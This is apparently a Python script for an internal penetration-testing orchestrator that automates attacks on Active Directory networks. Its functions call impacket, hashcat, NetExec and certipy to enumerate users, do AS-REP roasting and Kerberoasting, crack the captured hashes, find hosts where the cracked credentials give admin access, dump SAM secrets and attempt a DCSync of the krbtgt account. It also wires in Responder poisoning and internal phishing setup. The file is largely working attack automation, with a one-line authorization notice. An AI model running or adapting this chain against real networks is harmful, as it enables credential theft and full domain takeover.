#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ahualli_internal_orchestrator_interactive.py

Enhanced Interactive Ahualli Internal Penetration Testing Orchestrator

Features:
- Interactive menu system for contextual technique selection
- Intelligent recommendations based on current testing phase
- Legacy mode for automated execution
- Conference-validated techniques with success rates

USAGE:
  # Interactive mode (recommended)
  python3 ahualli_internal_orchestrator_interactive.py --interactive \
    --dc-ip 192.168.1.10 --domain ACME.LOCAL --targets 192.168.1.0/24 \
    --out-dir runs/interactive

  # Legacy automated mode
  python3 ahualli_internal_orchestrator_interactive.py \
    --graph-json offensive_workflow_ids.json \
    --dc-ip 192.168.1.10 --domain ACME.LOCAL --targets 192.168.1.0/24 \
    --username user --password pass --out-dir runs/auto

Legal: Authorization from data owner REQUIRED.
"""

import argparse
import json
import os
import re
import shutil
import subprocess
import sys
import time
from datetime import datetime
from pathlib import Path
from typing import Dict, List, Tuple, Optional

# Import the interactive menu system
from interactive_menu import InteractiveMenu, TestingPhase, create_interactive_session

# Import enhanced credential handlers
from enhanced_credential_handlers import (
    enhanced_network_discovery,
    ldap_credential_discovery, 
    advanced_responder_attacks,
    configuration_credential_harvesting,
    internal_phishing_setup
)

# ----------------------------
# Helpers / shell integration
# ----------------------------

def run(cmd: List[str], timeout: int = 900, cwd: Optional[Path] = None) -> Tuple[int, str, str]:
    """Run a command and return (rc, stdout, stderr)."""
    p = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, cwd=cwd)
    try:
        out, err = p.communicate(timeout=timeout)
    except subprocess.TimeoutExpired:
        p.kill()
        return 124, "", f"Timeout after {timeout}s: {' '.join(cmd)}"
    return p.returncode, out.decode(errors="ignore"), err.decode(errors="ignore")

def write_text(path: Path, content: str):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(content)

def append_jsonl(path: Path, obj: Dict):
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("a") as f:
        f.write(json.dumps(obj, ensure_ascii=False) + "\
")

def safe_name(s: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", s)[:120]

# ----------------------------
# Orchestrator State
# ----------------------------

class State:
    def __init__(self, out_dir: Path):
        self.out_dir = out_dir
        self.paths = {
            "log": out_dir / "runner.log.jsonl",
            "state": out_dir / "runner_state.json",
            "users": out_dir / "ad_users.txt",
            "asrep_hashes": out_dir / "asrep_hashes.txt",
            "tgs_hashes": out_dir / "tgs_hashes.txt",
            "kerberoast_raw": out_dir / "kerberoast_raw.txt",
            "hashcat_pot": out_dir / "hashcat.potfile",
            "cracked_creds": out_dir / "cracked_credentials.json",
            "admin_hosts": out_dir / "admin_hosts.txt",
            "secretsdump_dir": out_dir / "secretsdump",
            "certipy_dir": out_dir / "certipy",
        }
        self.cracked_creds: List[Dict] = []
        self.admin_hosts: List[str] = []

    def log(self, **kwargs):
        kwargs["ts"] = datetime.now().isoformat()
        append_jsonl(self.paths["log"], kwargs)

    def save(self):
        data = {
            "cracked_creds": self.cracked_creds,
            "admin_hosts": self.admin_hosts,
        }
        write_text(self.paths["state"], json.dumps(data, indent=2))

# ----------------------------
# Core Technique Functions
# ----------------------------

def enumerate_ad_users(state: State, domain: str, dc_ip: str, username: Optional[str], password: Optional[str]):
    """Enumerate AD users and save to users file"""
    state.log(step="enumerate_ad_users_start", domain=domain)
    
    if username and password:
        # Authenticated enumeration
        cmd = ["impacket-GetADUsers", f"{domain}/{username}:{password}", "-dc-ip", dc_ip, "-all"]
    else:
        # Anonymous enumeration attempt
        cmd = ["ldapsearch", "-x", "-h", dc_ip, "-b", f"DC={domain.replace('.',',DC=')}", 
               "(objectClass=user)", "sAMAccountName"]
    
    rc, out, err = run(cmd, timeout=300)
    
    if rc == 0:
        # Extract usernames
        if "sAMAccountName" in out:
            users = set()
            for line in out.splitlines():
                if line.strip().startswith("sAMAccountName:"):
                    user = line.split(":")[1].strip()
                    users.add(user)
            
            if users:
                write_text(state.paths["users"], "\
".join(sorted(users)))
                state.log(step="enumerate_ad_users_success", users_found=len(users))
            else:
                state.log(step="enumerate_ad_users_no_results")
        else:
            # Handle impacket output format
            users = re.findall(r'sAMAccountName: ([^\
\\r]+)', out)
            if users:
                write_text(state.paths["users"], "\
".join(users))
                state.log(step="enumerate_ad_users_success", users_found=len(users))
    else:
        state.log(step="enumerate_ad_users_failed", error=err[:500])

def asrep_roast(state: State, domain: str, dc_ip: str, users_file: Path) -> bool:
    """AS-REP roasting attack"""
    state.log(step="asrep_roast_start")
    
    if not users_file.exists():
        state.log(step="asrep_roast_no_users_file")
        return False
    
    users = users_file.read_text().strip().split("\
")
    hashes = []
    
    for user in users[:50]:  # Limit to 50 users
        if not user.strip():
            continue
            
        cmd = ["impacket-GetNPUsers", f"{domain}/{user}", "-no-pass", "-dc-ip", dc_ip, "-format", "hashcat"]
        rc, out, err = run(cmd, timeout=60)
        
        if rc == 0 and "$krb5asrep$" in out:
            hashes.append(out.strip())
            state.log(step="asrep_hash_found", user=user)
    
    if hashes:
        write_text(state.paths["asrep_hashes"], "\
".join(hashes))
        state.log(step="asrep_roast_success", hashes_found=len(hashes))
        return True
    
    state.log(step="asrep_roast_no_hashes")
    return False

def kerberoast(state: State, domain: str, dc_ip: str, username: str, password: str) -> bool:
    """Kerberoasting attack"""
    state.log(step="kerberoast_start")
    
    cmd = ["impacket-GetUserSPNs", f"{domain}/{username}:{password}", "-dc-ip", dc_ip, "-request", "-format", "hashcat"]
    rc, out, err = run(cmd, timeout=600)
    
    if rc == 0 and "$krb5tgs$" in out:
        write_text(state.paths["tgs_hashes"], out)
        
        # Count hashes
        hash_count = out.count("$krb5tgs$")
        state.log(step="kerberoast_success", hashes_found=hash_count)
        return True
    
    state.log(step="kerberoast_failed", error=err[:500])
    return False

def crack_hashes(state: State, hash_file: Path, mode: int) -> int:
    """Crack hashes using hashcat"""
    if not hash_file.exists():
        return 0
    
    state.log(step="crack_hashes_start", mode=mode)
    
    # Try common passwords first
    wordlist = "/usr/share/wordlists/rockyou.txt"
    if not Path(wordlist).exists():
        wordlist = "/usr/share/wordlists/fasttrack.txt"
    
    cmd = ["hashcat", "-m", str(mode), str(hash_file), wordlist, "--potfile-path", str(state.paths["hashcat_pot"]), "--quiet"]
    rc, out, err = run(cmd, timeout=1800)  # 30 minute timeout
    
    # Parse potfile for cracked passwords
    cracked_count = 0
    if state.paths["hashcat_pot"].exists():
        for line in state.paths["hashcat_pot"].read_text().splitlines():
            if ":" in line:
                hash_part, password = line.split(":", 1)
                
                # Extract username from hash if possible
                username = "unknown"
                if "$krb5" in hash_part:
                    # Try to extract username from Kerberos hash
                    if "@" in hash_part:
                        username = hash_part.split("@")[0].split("$")[-1]
                
                state.cracked_creds.append({
                    "user": username,
                    "password": password,
                    "source": f"hashcat_mode_{mode}",
                    "hash": hash_part[:50] + "..." if len(hash_part) > 50 else hash_part
                })
                cracked_count += 1
    
    if cracked_count > 0:
        state.save()
        state.log(step="crack_hashes_success", cracked=cracked_count)
    else:
        state.log(step="crack_hashes_no_results")
    
    return cracked_count

def netexec_admin_sweep(state: State, targets: str, domain: str, creds: List[Tuple[str, str]]) -> int:
    """Use NetExec to find admin access"""
    state.log(step="netexec_admin_sweep_start")
    
    admin_hosts = []
    for username, password in creds[:5]:  # Limit to 5 credential pairs
        cmd = ["netexec", "smb", targets, "-u", username, "-p", password, "--local-auth", "--continue-on-success"]
        rc, out, err = run(cmd, timeout=600)
        
        if rc == 0:
            # Parse output for admin access indicators
            for line in out.splitlines():
                if "(Pwn3d!)" in line:
                    host_match = re.search(r'(\\d+\\.\\d+\\.\\d+\\.\\d+)', line)
                    if host_match:
                        host = host_match.group(1)
                        if host not in admin_hosts:
                            admin_hosts.append(host)
                            state.log(step="admin_host_found", host=host, user=username)
    
    if admin_hosts:
        state.admin_hosts.extend(admin_hosts)
        write_text(state.paths["admin_hosts"], "\
".join(state.admin_hosts))
        state.save()
    
    state.log(step="netexec_admin_sweep_complete", admin_hosts=len(admin_hosts))
    return len(admin_hosts)

def secretsdump_on_admin_hosts(state: State, domain: str, creds: List[Tuple[str, str]]) -> int:
    """Run secretsdump on admin hosts"""
    if not state.admin_hosts or not creds:
        return 0
    
    state.log(step="secretsdump_start")
    dump_dir = state.paths["secretsdump_dir"]
    dump_dir.mkdir(exist_ok=True)
    
    dumped_count = 0
    username, password = creds[0]  # Use first credential
    
    for host in state.admin_hosts[:3]:  # Limit to 3 hosts
        cmd = ["impacket-secretsdump", f"{domain}/{username}:{password}@{host}", "-outputfile", str(dump_dir / f"secrets_{host}")]
        rc, out, err = run(cmd, timeout=600)
        
        if rc == 0:
            dumped_count += 1
            state.log(step="secretsdump_success", host=host)
            
            # Parse for additional credentials
            sam_file = dump_dir / f"secrets_{host}.sam"
            if sam_file.exists():
                for line in sam_file.read_text().splitlines():
                    if ":::" in line and len(line.split(":")) >= 4:
                        parts = line.split(":")
                        user = parts[0]
                        nt_hash = parts[3]
                        if nt_hash and nt_hash != "31d6cfe0d16ae931b73c59d7e0c089c0":  # Not blank password
                            state.cracked_creds.append({
                                "user": user,
                                "password": f"[NT_HASH:{nt_hash}]",
                                "source": f"secretsdump_{host}",
                                "hash": nt_hash
                            })
        else:
            state.log(step="secretsdump_failed", host=host, error=err[:200])
    
    if dumped_count > 0:
        state.save()
    
    state.log(step="secretsdump_complete", dumped_hosts=dumped_count)
    return dumped_count

def load_internal_phase(graph_json: Path) -> Dict:
    """Load the internal network phase from workflow JSON"""
    if not graph_json.exists():
        return {"label": "Internal Network Pen Test"}
    
    try:
        with open(graph_json) as f:
            data = json.load(f)
        
        for node in data.get("nodes", []):
            if "internal" in node.get("category", "").lower():
                return node
        
        return {"label": "Internal Network Pen Test"}
    except:
        return {"label": "Internal Network Pen Test"}

def get_current_creds(state: State) -> List[Tuple[str, str]]:
    """Get current valid credentials from state"""
    creds = []
    for cred in state.cracked_creds:
        if not cred["password"].startswith("[NT_HASH:"):
            creds.append((cred["user"], cred["password"]))
    return creds

# ----------------------------
# Placeholder functions for advanced techniques
# ----------------------------

def certipy_find_and_attempt(state: State, domain: str, dc_ip: str, creds: List[Tuple[str, str]]) -> bool:
    """Basic ADCS certificate attacks"""
    state.log(step="certipy_basic_start")
    
    if not creds:
        return False
    
    username, password = creds[0]
    cmd = ["certipy", "find", "-u", f"{username}@{domain}", "-p", password, "-dc-ip", dc_ip, "-vulnerable"]
    rc, out, err = run(cmd, timeout=300)
    
    if rc == 0 and "Certificate Templates" in out:
        state.log(step="certipy_basic_success", templates_found=True)
        write_text(state.out_dir / "certipy_basic_output.txt", out)
        return True
    
    state.log(step="certipy_basic_failed")
    return False

def dcsync_if_possible(state: State, domain: str, dc_ip: str, creds: List[Tuple[str, str]]) -> bool:
    """Attempt DCSync attack"""
    state.log(step="dcsync_start")
    
    if not creds:
        return False
    
    username, password = creds[0]
    cmd = ["impacket-secretsdump", f"{domain}/{username}:{password}@{dc_ip}", "-just-dc-user", "krbtgt"]
    rc, out, err = run(cmd, timeout=300)
    
    if rc == 0 and "krbtgt:" in out:
        state.log(step="dcsync_success")
        write_text(state.out_dir / "dcsync_output.txt", out)
        return True
    
    state.log(step="dcsync_failed", error=err[:200])
    return False

def enhanced_adcs_attack(state: State, domain: str, dc_ip: str, creds: List[Tuple[str, str]]) -> bool:
    """Enhanced ADCS attacks"""
    state.log(step="enhanced_adcs_placeholder")
    return False

def enhanced_bloodhound_collection(state: State, domain: str, dc_ip: str, creds: List[Tuple[str, str]]) -> bool:
    """Enhanced BloodHound collection"""
    state.log(step="enhanced_bloodhound_placeholder")
    return False

def ntlm_coercion_attacks(state: State, domain: str, dc_ip: str, targets: str, creds: List[Tuple[str, str]]) -> bool:
    """NTLM coercion attacks"""
    state.log(step="ntlm_coercion_placeholder")
    return False

# ----------------------------
# Interactive Mode Implementation
# ----------------------------

def run_interactive_mode(args):
    """Run the orchestrator in interactive mode with technique selection"""
    print("🛡️  AHUALLI INTERACTIVE PENETRATION TESTING")
    print("=" * 50)
    
    args.out_dir.mkdir(parents=True, exist_ok=True)
    state = State(args.out_dir)
    state.log(event="interactive_runner_start", params=vars(args))
    
    # Create interactive menu session
    menu = create_interactive_session(args.domain, args.dc_ip, args.targets)
    
    # Map technique function names to actual functions
    technique_functions = {
        "enhanced_network_discovery": lambda: enhanced_network_discovery(state, args.targets, args.domain),
        "ldap_credential_discovery": lambda: ldap_credential_discovery(state, args.domain, args.dc_ip),
        "advanced_responder_attacks": lambda: advanced_responder_attacks(state, duration=180),
        "configuration_credential_harvesting": lambda: configuration_credential_harvesting(state, menu.state.discovered_hosts) if menu.state.discovered_hosts else [],
        "internal_phishing_setup": lambda: internal_phishing_setup(state, args.domain),
        "asrep_roast": lambda: asrep_roast(state, args.domain, args.dc_ip, state.paths["users"]),
        "kerberoast": lambda: kerberoast(state, args.domain, args.dc_ip, get_current_creds(state)[0][0], get_current_creds(state)[0][1]) if get_current_creds(state) else False,
        "netexec_admin_sweep": lambda: netexec_admin_sweep(state, args.targets, args.domain, get_current_creds(state)),
        "secretsdump_on_admin_hosts": lambda: secretsdump_on_admin_hosts(state, args.domain, get_current_creds(state)),
        "certipy_find_and_attempt": lambda: certipy_find_and_attempt(state, args.domain, args.dc_ip, get_current_creds(state)),
        "dcsync_if_possible": lambda: dcsync_if_possible(state, args.domain, args.dc_ip, get_current_creds(state)),
        "enhanced_adcs_attack": lambda: enhanced_adcs_attack(state, args.domain, args.dc_ip, get_current_creds(state)),
        "enhanced_bloodhound_collection": lambda: enhanced_bloodhound_collection(state, args.domain, args.dc_ip, get_current_creds(state)),
        "ntlm_coercion_attacks": lambda: ntlm_coercion_attacks(state, args.domain, args.dc_ip, args.targets, get_current_creds(state))
    }
    
    print(f"\
📁 Output directory: {args.out_dir.resolve()}")
    print(f"🎯 Target domain: {args.domain}")
    print(f"🖥️  Domain Controller: {args.dc_ip}")
    print(f"🌐 Target range: {args.targets}")
    
    # Initialize with user enumeration
    print("\
🔍 Performing initial user enumeration...")
    enumerate_ad_users(state, args.domain, args.dc_ip, None, None)
    
    executed_techniques = []
    
    while True:
        # Update menu state based on orchestrator state
        menu.update_state(
            has_credentials=len(state.cracked_creds) > 0,
            credential_count=len(state.cracked_creds),
            admin_hosts=state.admin_hosts,
            discovered_hosts=getattr(menu.state, 'discovered_hosts', []),
            previous_techniques=[t for t, _ in executed_techniques]
        )
        
        # Display menu and get technique selection
        selected_technique = menu.display_main_menu()
        
        if selected_technique is None:
            print("\
👋 Exiting interactive mode...")
            break
        
        print(f"\
🚀 Executing: {selected_technique.name}")
        print(f"📝 Description: {selected_technique.description}")
        print(f"⏱️  Estimated duration: {selected_technique.estimated_duration}")
        print(f"🎯 Risk level: {selected_technique.risk_level}")
        
        # Confirm execution
        confirm = input("\
Proceed with execution? [Y/n]: ").strip().lower()
        if confirm in ['n', 'no']:
            continue
        
        # Execute the selected technique
        success = False
        try:
            if selected_technique.function_name in technique_functions:
                print(f"\
▶️  Starting {selected_technique.name}...")
                result = technique_functions[selected_technique.function_name]()
                success = result if result is not None else True
                
                # Update state based on technique results
                if selected_technique.function_name == "enhanced_network_discovery":
                    if isinstance(result, list):
                        menu.state.discovered_hosts.extend(result)
                        menu.update_state(discovered_hosts=menu.state.discovered_hosts)
                
                elif "credential" in selected_technique.function_name:
                    # Check for new credentials
                    new_creds = len(state.cracked_creds)
                    if new_creds > menu.state.credential_count:
                        menu.update_state(credential_count=new_creds, has_credentials=True)
                
                elif selected_technique.function_name == "netexec_admin_sweep":
                    menu.update_state(admin_hosts=state.admin_hosts)
                
                elif selected_technique.function_name in ["asrep_roast", "kerberoast"]:
                    # Trigger hash cracking
                    if selected_technique.function_name == "asrep_roast" and success:
                        cracked = crack_hashes(state, state.paths["asrep_hashes"], mode=18200)
                        if cracked > 0:
                            menu.update_state(credential_count=len(state.cracked_creds), has_credentials=True)
                    elif selected_technique.function_name == "kerberoast" and success:
                        cracked = crack_hashes(state, state.paths["tgs_hashes"], mode=13100)
                        if cracked > 0:
                            menu.update_state(credential_count=len(state.cracked_creds), has_credentials=True)
                
                print(f"✅ {selected_technique.name} completed successfully" if success else f"⚠️  {selected_technique.name} completed with issues")
                
            else:
                print(f"❌ Function {selected_technique.function_name} not implemented")
                
        except Exception as e:
            print(f"❌ Error executing {selected_technique.name}: {str(e)}")
            state.log(step="technique_error", technique=selected_technique.name, error=str(e))
        
        # Record execution
        executed_techniques.append((selected_technique.name, success))
        state.log(step="technique_executed", technique=selected_technique.name, success=success)
        
        # Show current results summary
        print(f"\
📊 CURRENT RESULTS:")
        print(f"   • Credentials found: {len(state.cracked_creds)}")
        print(f"   • Admin hosts: {len(state.admin_hosts)}")
        print(f"   • Techniques executed: {len(executed_techniques)}")
        
        if state.cracked_creds:
            print("   • Recent credentials:")
            for cred in state.cracked_creds[-3:]:  # Show last 3
                print(f"     - {cred['user']}:{cred['password'][:20]}{'...' if len(cred['password']) > 20 else ''}")
        
        input("\
Press Enter to continue...")
    
    # Final summary
    state.save()
    state.log(event="interactive_runner_complete", techniques_executed=len(executed_techniques))
    
    print(f"\
🎉 Interactive session completed!")
    print(f"📁 Results saved to: {args.out_dir.resolve()}")
    print(f"📈 Techniques executed: {len(executed_techniques)}")
    print(f"🔑 Credentials discovered: {len(state.cracked_creds)}")
    print(f"💻 Admin hosts found: {len(state.admin_hosts)}")

# ----------------------------
# Legacy Mode Implementation  
# ----------------------------

def run_legacy_mode(args):
    """Run the orchestrator in legacy automated mode"""
    print("⚙️  AHUALLI LEGACY AUTOMATED MODE")
    print("=" * 40)
    
    args.out_dir.mkdir(parents=True, exist_ok=True)
    state = State(args.out_dir)
    state.log(event="legacy_runner_start", params=vars(args))

    # Confirm we have the internal node (for traceability)
    internal_node = load_internal_phase(args.graph_json)
    state.log(internal_node=internal_node.get("label"))

    print(f"\
📁 Output directory: {args.out_dir.resolve()}")
    print(f"🎯 Target domain: {args.domain}")
    print(f"🖥️  Domain Controller: {args.dc_ip}")
    print(f"🌐 Target range: {args.targets}")

    # === PHASE 1: CREDENTIAL ACQUISITION ===
    print("\
🔍 Phase 1: Credential Acquisition")
    
    discovered_hosts = []
    discovered_creds = []
    
    # Enhanced network discovery
    if args.enable_net_discovery:
        print("  • Enhanced network discovery...")
        discovered_hosts = enhanced_network_discovery(state, args.targets, args.domain)
        state.log(step="network_discovery_done", hosts_found=len(discovered_hosts))
    
    # LDAP credential discovery
    if args.enable_ldap_creds:
        print("  • LDAP credential discovery...")
        ldap_creds = ldap_credential_discovery(state, args.domain, args.dc_ip)
        discovered_creds.extend(ldap_creds)
        state.log(step="ldap_credential_discovery_done", creds_found=len(ldap_creds))
    
    # Advanced Responder attacks
    if args.enable_responder_advanced:
        print("  • Advanced Responder attacks...")
        responder_success = advanced_responder_attacks(state, duration=args.responder_duration)
        state.log(step="advanced_responder_done", success=responder_success)
    
    # Configuration credential harvesting
    if args.enable_config_harvest and discovered_hosts:
        print("  • Configuration credential harvesting...")
        config_creds = configuration_credential_harvesting(state, discovered_hosts)
        discovered_creds.extend(config_creds)
        state.log(step="config_harvesting_done", creds_found=len(config_creds))
    
    # Internal phishing setup
    if args.enable_phishing_setup:
        print("  • Internal phishing setup...")
        phishing_setup = internal_phishing_setup(state, args.domain)
        state.log(step="internal_phishing_setup_done", success=phishing_setup)

    # Standard user enumeration
    print("  • User enumeration...")
    enumerate_ad_users(state, args.domain, args.dc_ip, 
                      None if args.no_creds else args.username, 
                      None if args.no_creds else args.password)

    # AS-REP roasting
    print("  • AS-REP roasting...")
    if asrep_roast(state, args.domain, args.dc_ip, state.paths["users"]):
        cracked_count = crack_hashes(state, state.paths["asrep_hashes"], mode=18200)
        state.log(step="asrep_cracked", count=cracked_count)

    # Kerberoasting (if we have creds)
    if not args.no_creds:
        print("  • Kerberoasting...")
        if kerberoast(state, args.domain, args.dc_ip, args.username, args.password):
            cracked_count = crack_hashes(state, state.paths["tgs_hashes"], mode=13100)
            state.log(step="kerberoast_cracked", count=cracked_count)

    # === PHASE 2: LATERAL MOVEMENT ===
    print("\
🌐 Phase 2: Lateral Movement")
    
    # Build credential list
    creds = get_current_creds(state)
    if not args.no_creds and args.username and args.password:
        creds.insert(0, (args.username, args.password))
    
    # Add discovered credentials
    for discovered_cred in discovered_creds:
        if 'password' in discovered_cred:
            username = discovered_cred.get('username', 'administrator')
            password = discovered_cred['password']
            creds.append((username, password))
    
    # Remove duplicates
    unique_creds = []
    seen = set()
    for u, p in creds:
        key = (u.lower(), p)
        if key not in seen:
            unique_creds.append((u, p))
            seen.add(key)
    creds = unique_creds
    
    print(f"  • Total credentials to test: {len(creds)}")
    state.log(step="credential_consolidation", total_creds=len(creds))

    # NetExec admin sweep
    if creds:
        print("  • NetExec admin sweep...")
        admin_count = netexec_admin_sweep(state, args.targets, args.domain, creds)
        state.log(step="admin_hosts_found", count=admin_count)
    
    # Secretsdump on admin hosts
    if state.admin_hosts and creds:
        print("  • Secretsdump on admin hosts...")
        dumped = secretsdump_on_admin_hosts(state, args.domain, creds)
        state.log(step="secretsdump_hosts", dumped=dumped)

    # === PHASE 3: PRIVILEGE ESCALATION ===
    print("\
⬆️  Phase 3: Privilege Escalation")
    
    # Basic ADCS
    if creds:
        print("  • Basic ADCS attacks...")
        tried = certipy_find_and_attempt(state, args.domain, args.dc_ip, creds)
        state.log(step="certipy_attempted", tried=tried)

    # DCSync attempt
    if creds:
        print("  • DCSync attempt...")
        success = dcsync_if_possible(state, args.domain, args.dc_ip, creds)
        state.log(step="dcsync_done", success=success)

    # === PHASE 4: ADVANCED TECHNIQUES ===
    print("\
🚀 Phase 4: Advanced Techniques")
    
    # Enhanced ADCS
    if args.enable_adcs and creds:
        print("  • Enhanced ADCS attacks...")
        adcs_success = enhanced_adcs_attack(state, args.domain, args.dc_ip, creds)
        state.log(step="enhanced_adcs_done", success=adcs_success)

    # Enhanced BloodHound
    if args.enable_enhanced_bh and creds:
        print("  • Enhanced BloodHound collection...")
        bh_success = enhanced_bloodhound_collection(state, args.domain, args.dc_ip, creds)
        state.log(step="enhanced_bloodhound_done", success=bh_success)

    # NTLM coercion
    if args.enable_coercion and creds:
        print("  • NTLM coercion attacks...")
        coercion_success = ntlm_coercion_attacks(state, args.domain, args.dc_ip, args.targets, creds)
        state.log(step="ntlm_coercion_done", success=coercion_success)

    # Final summary
    state.save()
    state.log(event="legacy_runner_complete")
    
    print(f"\
✅ Legacy mode completed!")
    print(f"📁 Results saved to: {args.out_dir.resolve()}")
    print(f"🔑 Credentials discovered: {len(state.cracked_creds)}")
    print(f"💻 Admin hosts found: {len(state.admin_hosts)}")

# ----------------------------
# Main Function
# ----------------------------

def main():
    ap = argparse.ArgumentParser(
        description="Interactive Ahualli Internal Penetration Testing Orchestrator",
        epilog="""
Modes:
  • Interactive Mode (recommended): Contextual technique selection with intelligent recommendations
  • Legacy Mode: Automated execution with command-line flags
  
Examples:
  # Interactive mode with guided technique selection
  python3 ahualli_internal_orchestrator_interactive.py --interactive \\
    --dc-ip 192.168.1.10 --domain ACME.LOCAL --targets 192.168.1.0/24 \\
    --out-dir runs/interactive
  
  # Legacy automated mode
  python3 ahualli_internal_orchestrator_interactive.py \\
    --graph-json offensive_workflow_ids.json \\
    --dc-ip 192.168.1.10 --domain ACME.LOCAL --targets 192.168.1.0/24 \\
    --username user --password pass --out-dir runs/auto \\
    --enable-adcs --enable-enhanced-bh
        """,
        formatter_class=argparse.RawDescriptionHelpFormatter
    )
    
    # Mode selection
    ap.add_argument("--interactive", action="store_true", 
                   help="Use interactive menu for technique selection (recommended)")
    
    # Core parameters (required for both modes)
    ap.add_argument("--out-dir", required=True, type=Path, help="Workspace directory")
    ap.add_argument("--dc-ip", required=True, help="Domain Controller IP")
    ap.add_argument("--domain", required=True, help="AD Domain (e.g., ACME.LOCAL)")
    ap.add_argument("--targets", required=True, help="Target scope (e.g., 192.168.56.0/24)")
    
    # Legacy mode parameters
    ap.add_argument("--graph-json", type=Path, help="offensive_workflow_ids.json (legacy mode)")
    ap.add_argument("--username", help="DOMAIN\\\\user or user (legacy mode)")
    ap.add_argument("--password", help="User password (legacy mode)")
    ap.add_argument("--no-creds", action="store_true", help="Start without credentials (legacy mode)")
    
    # Legacy technique options (kept for compatibility)
    ap.add_argument("--enable-adcs", action="store_true", help="Enable ADCS certificate attacks (legacy)")
    ap.add_argument("--enable-azure", action="store_true", help="Enable Azure/Entra ID enumeration (legacy)")
    ap.add_argument("--enable-coercion", action="store_true", help="Enable NTLM coercion attacks (legacy)")
    ap.add_argument("--enable-trusts", action="store_true", help="Enable trust relationship abuse (legacy)")
    ap.add_argument("--enable-sccm", action="store_true", help="Enable SCCM exploitation (legacy)")
    ap.add_argument("--enable-enhanced-bh", action="store_true", help="Enable enhanced BloodHound collection (legacy)")
    
    # Legacy credential acquisition options
    ap.add_argument("--enable-net-discovery", action="store_true", help="Enable enhanced network discovery (legacy)")
    ap.add_argument("--enable-ldap-creds", action="store_true", help="Enable LDAP credential discovery (legacy)")
    ap.add_argument("--enable-responder-advanced", action="store_true", help="Enable advanced Responder attacks (legacy)")
    ap.add_argument("--enable-config-harvest", action="store_true", help="Enable configuration credential harvesting (legacy)")
    ap.add_argument("--enable-phishing-setup", action="store_true", help="Setup internal phishing infrastructure (legacy)")
    ap.add_argument("--responder-duration", type=int, default=180, help="Responder capture duration in seconds (legacy)")
    
    args = ap.parse_args()
    
    # Validate arguments based on mode
    if args.interactive:
        print("🎯 Starting Interactive Mode")
        return run_interactive_mode(args)
    else:
        print("⚙️  Starting Legacy Mode")
        if not args.graph_json:
            print("❌ Error: --graph-json required for legacy mode")
            print("💡 Tip: Use --interactive for guided technique selection")
            sys.exit(1)
        return run_legacy_mode(args)

if __name__ == "__main__":
    main()